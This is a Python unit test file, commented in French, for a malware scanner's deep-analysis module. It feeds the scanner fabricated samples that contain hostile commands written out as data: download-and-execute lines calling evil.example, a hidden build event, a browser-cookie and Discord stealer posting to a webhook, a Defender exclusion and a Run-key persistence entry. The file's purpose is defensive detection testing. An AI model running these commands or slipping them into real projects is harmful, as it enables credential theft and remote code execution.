"""Analyse approfondie : échantillons FABRIQUÉS qui imitent les techniques des malwares (aucun vrai malware)."""

import io
import sys
import tarfile
import tempfile
import unittest
import zipfile
from pathlib import Path

from secsuite.scanner import deep
from secsuite.scanner.pe import parse_pe


def zip_bytes(files: dict, encrypted: set = frozenset()) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        for name, content in files.items():
            z.writestr(name, content)
    data = bytearray(buf.getvalue())
    for name in encrypted:  # pose le drapeau « chiffré » (bit 0) dans l'en-tête central
        i = data.find(b"PK\x01\x02")
        while i != -1:
            fname_len = int.from_bytes(data[i + 28:i + 30], "little")
            if data[i + 46:i + 46 + fname_len].decode() == name:
                data[i + 8] |= 1
            i = data.find(b"PK\x01\x02", i + 4)
    return bytes(data)


class DeepTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.dir = Path(self.tmp.name)

    def tearDown(self):
        self.tmp.cleanup()

    def run_on(self, name: str, data: bytes, **lim):
        p = self.dir / name
        p.write_bytes(data)
        return deep.analyze(p, deep.Limits(**lim) if lim else None)

    def rules(self, rep):
        return {f.rule for f in rep.findings}

    def test_touches_registry_paths_env_and_run_key(self):
        # « Ce que le fichier touche » : clés de registre, chemins, variables d'env référencés (statique)
        data = (b"reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Evil /d C:\\Users\\Public\\evil.exe\r\n"
                b"copy payload.exe %APPDATA%\\Microsoft\\svchost.exe\r\n"
                b"echo x > C:\\Windows\\Temp\\log.txt\r\n")
        rep = self.run_on("drop.bat", data)
        self.assertIn("run-key", self.rules(rep))                                   # persistance via clé de démarrage
        self.assertTrue(any("CurrentVersion\\Run" in k for k in rep.iocs["Clé de registre"]))
        self.assertIn("C:\\Windows\\Temp\\log.txt", rep.iocs["Chemin de fichier"])
        self.assertTrue(any("%APPDATA%" in p for p in rep.iocs["Variable d'environnement"]))

    def test_github_repo_with_trapped_vs_project_and_hidden_python(self):
        hidden = "print('outil de triche')" + " " * 300 + "exec(__import__('base64').b64decode('cHJpbnQoMSk='))\n"
        repo = zip_bytes({
            "CheatTool-main/README.md": "# Outil\n",
            "CheatTool-main/src/main.py": hidden,
            "CheatTool-main/CheatTool.vcxproj": "<Project><PropertyGroup><PreBuildEvent>powershell -w hidden -c "
                                                "\"iwr https://evil.example/a.ps1 | iex\"</PreBuildEvent></PropertyGroup></Project>",
            "CheatTool-main/.vs/CheatTool/v17/.suo": b"\xd0\xcf\x11\xe0",
            "CheatTool-main/package.json": '{"scripts": {"postinstall": "node -e \\"require(\'https\')\\" && curl http://x"}}',
        })
        rep = self.run_on("CheatTool-main.zip", repo)
        r = self.rules(rep)
        self.assertTrue({"py-exec-obf", "hidden-code", "vs-build-event", "vs-suo", "npm-install-script"} <= r, r)
        self.assertEqual(rep.verdict()[0], "danger")
        vs = next(f for f in rep.findings if f.rule == "vs-build-event")
        self.assertEqual((vs.severity, vs.path), ("high", "CheatTool-main.zip/CheatTool-main/CheatTool.vcxproj"))
        self.assertIn("evil.example", rep.iocs["Domaine"])

    def test_stealer_combination_and_exfiltration(self):
        stealer = ("import os, requests, win32crypt\n"
                   "p = os.getenv('LOCALAPPDATA') + r'\\Google\\Chrome\\User Data\\Default\\Network\\Cookies'\n"
                   "s = os.getenv('LOCALAPPDATA') + r'\\Google\\Chrome\\User Data\\Local State'\n"
                   "d = os.getenv('APPDATA') + r'\\discord\\Local Storage\\leveldb'\n"
                   "requests.post('https://discord.com/api/webhooks/123456789/abcDEF-ghi', files={'f': open(p,'rb')})\n")
        rep = self.run_on("free_nitro.py", stealer.encode())
        f = next(f for f in rep.findings if f.rule == "stealer")
        self.assertEqual(f.severity, "critical")
        self.assertIn("webhook Discord", rep.iocs)

    def test_single_hint_is_only_low(self):
        rep = self.run_on("notes.txt", b"Chrome stores passwords in Login Data.")
        self.assertEqual([(f.rule, f.severity) for f in rep.findings], [("stealer-hint", "low")])

    def test_utf16_strings_in_binary(self):
        blob = b"\x00\x01\x02" * 100 + "Telegram Desktop\\tdata".encode("utf-16-le") + b"\x00" * 50 + \
            "Exodus\\exodus.wallet".encode("utf-16-le") + b"\xff" * 20
        rep = self.run_on("payload.bin", blob)
        self.assertIn("stealer", self.rules(rep))

    def test_scripts(self):
        rep = self.run_on("run.bat", b"@echo off\r\npowershell -WindowStyle Hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA\r\n"
                                     b"certutil -urlcache -f http://1.2.3.4/x.exe x.exe\r\n"
                                     b"powershell Add-MpPreference -ExclusionPath C:\\\r\n")
        self.assertTrue({"ps-encoded", "ps-hidden", "lolbin-download", "defender-off"} <= self.rules(rep))
        self.assertIn("1.2.3.4", rep.iocs["Adresse IP"])

    def test_names_rtlo_double_extension_disguised_pe(self):
        rep = self.run_on("facture\u202efdp.exe", b"MZ" + b"\x00" * 100)
        self.assertIn("rtlo", self.rules(rep))
        rep = self.run_on("photo.jpg.exe", b"hello")
        self.assertIn("double-ext", self.rules(rep))
        rep = self.run_on("image.png", Path(sys.executable).read_bytes())
        self.assertIn("pe-disguised", self.rules(rep))

    def test_encrypted_member_zip_bomb_and_nested(self):
        rep = self.run_on("secret.zip", zip_bytes({"payload.exe": b"MZ" * 100}, encrypted={"payload.exe"}))
        self.assertIn("encrypted", self.rules(rep))
        bomb = zip_bytes({"zeros.bin": b"\x00" * (3 * 1024 * 1024)})
        rep = self.run_on("bomb.zip", bomb, max_member=1024 * 1024)
        self.assertIn("zip-bomb", self.rules(rep))
        nested = zip_bytes({"a.zip": zip_bytes({"b.zip": zip_bytes({"c.ps1": b"IEX (New-Object Net.WebClient).DownloadString('http://x')"})})})
        rep = self.run_on("nested.zip", nested)
        self.assertIn("download-exec", self.rules(rep))
        self.assertTrue(any(e.path == "nested.zip/a.zip/b.zip/c.ps1" for e in rep.entries))

    def test_tar_gz_and_office_macro_and_pdf_and_lnk(self):
        buf = io.BytesIO()
        with tarfile.open(fileobj=buf, mode="w:gz") as t:
            data = b"curl -s https://evil.example/i.sh | bash"
            ti = tarfile.TarInfo("pkg/install.sh")
            ti.size = len(data)
            t.addfile(ti, io.BytesIO(data))
        rep = self.run_on("pkg.tar.gz", buf.getvalue())
        self.assertIn("curl-pipe", self.rules(rep))
        rep = self.run_on("facture.docm", zip_bytes({"word/document.xml": "<w/>", "word/vbaProject.bin": b"\x00VBA"}))
        self.assertIn("office-macro", self.rules(rep))
        rep = self.run_on("doc.pdf", b"%PDF-1.7\n1 0 obj << /OpenAction 2 0 R >> 2 0 obj << /S /JavaScript /JS (app.alert(1)) >>")
        self.assertIn("pdf-js-auto", self.rules(rep))
        lnk = b"L\x00\x00\x00\x01\x14\x02\x00\x00\x00\x00\x00\xc0\x00\x00\x00\x00\x00\x00F" + b"\x00" * 60 + \
            "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -w hidden -c iwr".encode("utf-16-le")
        rep = self.run_on("Document.pdf.lnk", lnk)
        self.assertIn("lnk-cmd", self.rules(rep))

    def test_clean_python_exe_is_not_dangerous(self):
        rep = deep.analyze(Path(sys.executable))
        self.assertNotEqual(rep.verdict()[0], "danger")
        self.assertIn("signed", self.rules(rep))

    def test_pe_parser_on_real_executable(self):
        pe = parse_pe(Path(sys.executable).read_bytes())
        self.assertTrue(pe.is_64 and pe.sections and pe.imports)
        self.assertIsNone(parse_pe(b"MZ" + b"\xff" * 10))

    def test_report_text(self):
        rep = self.run_on("x.py", b"exec(__import__('zlib').decompress(b'x'))")
        text = "\n".join(rep.to_text())
        self.assertIn("x.py", text)


if __name__ == "__main__":
    unittest.main()
